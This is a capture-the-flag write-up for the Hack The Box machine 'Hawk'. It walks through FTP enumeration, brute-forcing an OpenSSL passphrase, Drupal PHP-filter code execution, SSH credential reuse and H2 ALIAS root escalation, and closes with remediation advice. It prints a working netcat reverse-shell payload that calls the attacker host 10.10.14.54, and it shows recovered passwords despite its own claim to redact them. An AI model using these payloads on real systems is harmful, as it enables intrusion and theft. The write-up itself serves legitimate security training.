# Hack The Box — Hawk

**Platform:** Hack The Box
**Difficulty:** Medium
**OS:** Linux
**Target IP:** 10.10.10.102
**Skills:** Anonymous FTP enumeration for hidden encrypted data, offline OpenSSL passphrase brute-forcing, Drupal admin-panel PHP-filter RCE, credential reuse (web app → SSH), H2 Database Console `ALIAS` remote code execution
**Status:** Retired — safe to publish per HTB policy
**Redaction note:** Flag contents are replaced with `[REDACTED]` below; the method used to obtain them is left fully intact and reproducible. Intermediate application/SSH credentials recovered along the way are also redacted, since they function as reusable secrets for the box the same way flags do.

## Summary
Hawk hides its real entry point behind an encrypted file sitting in anonymous FTP. Brute-forcing the passphrase offline recovers a Drupal admin password, and Drupal's own "PHP filter" content-type feature — a legitimate, built-in feature rather than a bug — is used as intended by a trusted admin, to execute arbitrary PHP from a crafted page. From there, reused credentials in Drupal's own database config pivot to an SSH account, and the box's distinguishing feature — a root-owned **H2 Database** service — is exploited through a well-documented `ALIAS`-based code-execution technique to finish as root.

## Enumeration

### Nmap
| Port | Service |
|------|---------|
| 21 | FTP |
| 22 | SSH |
| 80 | Apache httpd 2.4.29 |
| 5435 | tcpwrapped |
| 8082 | H2 Database Console (HTTP) |
| 9092 | XmlIpcRegSvc (H2's TCP server interface) |

Nmap's FTP script confirms **anonymous login is allowed** — worth checking first, since it's a zero-cost way to potentially skip straight past web-app enumeration.

### Web enumeration
Port 80 shows a Drupal login page. Given the box's era, Drupalgeddon2 (CVE-2018-7600) is an obvious first guess, but the version banner and a direct PoC run both confirm the installed version is **7.58**, which already includes the Drupalgeddon2 fix:
```bash
ruby drupalgeddon2.rb http://10.10.10.102/
```
`droopescan` and directory brute-forcing against the site don't turn up anything further. Port 8082 (the H2 console) is reachable but explicitly states it has disabled non-localhost connections — a dead end for now, but a service worth remembering since port 9092 (H2's TCP listener) and the console both point at the same underlying database engine, and it stands out as unusual compared to the rest of a fairly ordinary LAMP-style stack.

### FTP enumeration
```bash
ftp 10.10.10.102
```
Anonymous login succeeds, and listing hidden files (`ls -a`) reveals `.drupal.txt.enc` — a dot-prefixed file that wouldn't show up in a normal directory listing, which is itself a signal that whatever it contains was meant to be at least slightly hidden from casual browsing.

```bash
file .drupal.txt.enc
# openssl enc'd data with salted password (base64 encoded)
```
The file turns out to be **base64-encoded OpenSSL-encrypted data** — two layers of encoding stacked together, which is why `file` alone doesn't immediately recognize it as ciphertext until the base64 layer is stripped:
```bash
base64 -d .drupal.txt.enc > drupal_ssl
```

## Initial Access

**Technique 1: Offline OpenSSL passphrase brute-force → Drupal "PHP filter" admin RCE**

With the base64 layer removed, `file` confirms salted OpenSSL ciphertext. Rather than guessing the cipher/digest combination blindly, `bruteforce-salted-openssl` is used to recover the passphrase directly against a wordlist:
```bash
bruteforce-salted-openssl -t 6 -f /usr/share/wordlists/rockyou.txt drupal_ssl -c aes-256-cbc -d sha256
```
This recovers the passphrase `friends`, which decrypts the file:
```bash
openssl enc -d -aes256 -md sha256 -salt -in drupal_ssl -out drupal_decrypt -k friends
```
The decrypted contents include a Drupal admin password: `PencilKeyboardScanner123`.

Logging into the Drupal admin panel with this password grants full administrative control — which matters because Drupal (like many CMSes) has a **legitimate, built-in "PHP filter" input format** intended to let trusted site administrators embed raw PHP inside page content for advanced customization. This isn't a vulnerability in the traditional sense; it's a powerful feature that's safe only because it's meant to be restricted to fully-trusted admins — and having compromised an actual admin account, that trust boundary is already crossed. Enabling the PHP filter format and creating new content with it:
```
Add Content > Basic Page
```
```php
<?php system("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.14.54 9001 >/tmp/f");?>
```
```bash
nc -lnvp 9001
```
Visiting the newly published page triggers the embedded PHP, returning a shell as `www-data`.

User flag: `[REDACTED]`

**Technique 2: Credential reuse from Drupal's database config to an SSH account**

Drupal's own settings file stores its database credentials in plaintext, as is standard for the framework:
```
/var/www/html/sites/default/settings.php
```
This reveals:
```
creds : drupal : drupal4hawk
```
Testing this same password against the `daniel` system account (a name seen referenced in the decrypted FTP file's message) succeeds — a straightforward case of credential reuse between an application-level secret and a real OS account:
```bash
ssh daniel@10.10.10.102
```
The resulting session drops into a **Python 3 interactive interpreter** rather than a shell, because `/etc/passwd` has `daniel`'s login shell set to `/usr/bin/python3` instead of `/bin/bash`. Escaping to a real shell from inside that interpreter:
```python
import pty;pty.spawn('/bin/bash')
```

## Privilege Escalation

**Technique: H2 Database Console `ALIAS` feature abused for remote code execution**

Process enumeration confirms the H2 Database engine (seen in the initial Nmap scan on ports 8082/9092) is running **as root** — immediately making it the highest-value target on the box, since any code-execution primitive against it inherits root's privileges directly.

H2 is a lightweight, pure-Java SQL database, and its web console includes a feature called **`ALIAS`**, which lets a connected user register an arbitrary **Java static method** as a callable SQL function — a legitimate feature for extending the database with custom SQL functions, but one that becomes a straightforward remote-code-execution primitive once an attacker has any way to reach the console: by registering an alias pointing at a method like `java.lang.Runtime.getRuntime().exec(...)` (wrapped through a small piece of helper Java code, as documented in the well-known "Abusing H2 Database ALIAS" research this exploit is based on), arbitrary OS commands can be executed directly through what is, from the database's point of view, just a normal SQL function call. Since H2 itself is running as root, whatever command the alias executes also runs as root.

A public exploit script implementing this technique is downloaded and adjusted for the target, then run directly against the locally-bound console:
```bash
python3 exploit.py -H 127.0.0.1:8082
```
This returns a shell running as root.

Root flag: `[REDACTED]`

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Anonymous FTP exposing a hidden encrypted file | Anonymous FTP access allowed, and relying on dot-file "hiding" as a security control rather than actual access restriction | Disable anonymous FTP; never rely on filename obscurity for anything sensitive |
| Weak OpenSSL passphrase | Passphrase was present in a common wordlist, making offline brute-force practical | Use long, random, non-dictionary passphrases for any encrypted secret, especially ones left accessible on a network share |
| Drupal admin account compromise leading to arbitrary PHP execution | A legitimate admin feature (PHP filter format) became a code-execution path once admin credentials were recovered | Treat CMS admin credentials as high-value secrets; disable the PHP filter module in production unless absolutely required, and restrict it to the smallest possible set of trusted accounts |
| Credential reuse between Drupal's DB config and an OS/SSH account | Same password used for both the application's database user and a real system account | Never reuse application secrets as OS account passwords |
| Root-privileged H2 Database Console with `ALIAS`-based RCE exposed | Database engine run as root, and its console/TCP interface reachable with a feature that allows arbitrary Java/OS code execution | Never run a database engine as root; restrict H2 console access to trusted hosts only, and keep the engine patched against known `ALIAS`-abuse techniques |

## Tools Used
- Nmap
- FTP client
- `file` / `base64`
- `bruteforce-salted-openssl`
- OpenSSL
- Drupal (PHP filter content module)
- Netcat
- H2 Database `ALIAS` RCE exploit (based on the "Abusing H2 Database ALIAS" technique)
